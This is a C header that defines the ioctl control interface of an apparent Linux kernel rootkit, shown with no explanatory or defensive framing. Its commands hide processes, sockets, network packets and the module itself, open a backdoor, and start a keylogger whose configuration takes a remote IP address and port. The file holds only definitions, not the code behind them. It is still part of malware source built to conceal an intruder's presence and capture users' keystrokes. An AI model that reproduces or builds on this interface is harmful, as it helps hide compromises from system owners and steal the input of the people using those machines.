#ifndef _RK_IOCTL_H
#define _RK_IOCTL_H

#define RKCTL_PROC_NAME "rkctl"
#define RKCTL_IOC_MAGIC 0xff
#define RKCTL_PING _IOWR(RKCTL_IOC_MAGIC, 0x0, char[4])
#define RKCTL_PID_HIDE _IO(RKCTL_IOC_MAGIC, 0x1)
#define RKCTL_PID_UNHIDE _IO(RKCTL_IOC_MAGIC, 0x2)
#define RKCTL_BACKDOOR _IO(RKCTL_IOC_MAGIC, 0x3)
#define RKCTL_BACKDOOR_USE_TTY _IO(RKCTL_IOC_MAGIC, 0x4)
#define RKCTL_MODULE_SHOW _IO(RKCTL_IOC_MAGIC, 0x5)
#define RKCTL_SOCK_HIDE _IO(RKCTL_IOC_MAGIC, 0x6)
#define RKCTL_SOCK_UNHIDE _IO(RKCTL_IOC_MAGIC, 0x7)
#define RKCTL_KEYLOG_START _IOW(RKCTL_IOC_MAGIC, 0x8, struct rkctl_keylog_cfg)
#define RKCTL_KEYLOG_STOP _IO(RKCTL_IOC_MAGIC, 0x9)
#define RKCTL_PACK_HIDE _IOW(RKCTL_IOC_MAGIC, 0xa, struct rkctl_ip)
#define RKCTL_PACK_UNHIDE _IO(RKCTL_IOC_MAGIC, 0xb)

struct rkctl_ip {
    unsigned short family;
    unsigned char addr[16];
};

struct rkctl_keylog_cfg {
    struct rkctl_ip ip;
    unsigned short port;
};

#endif
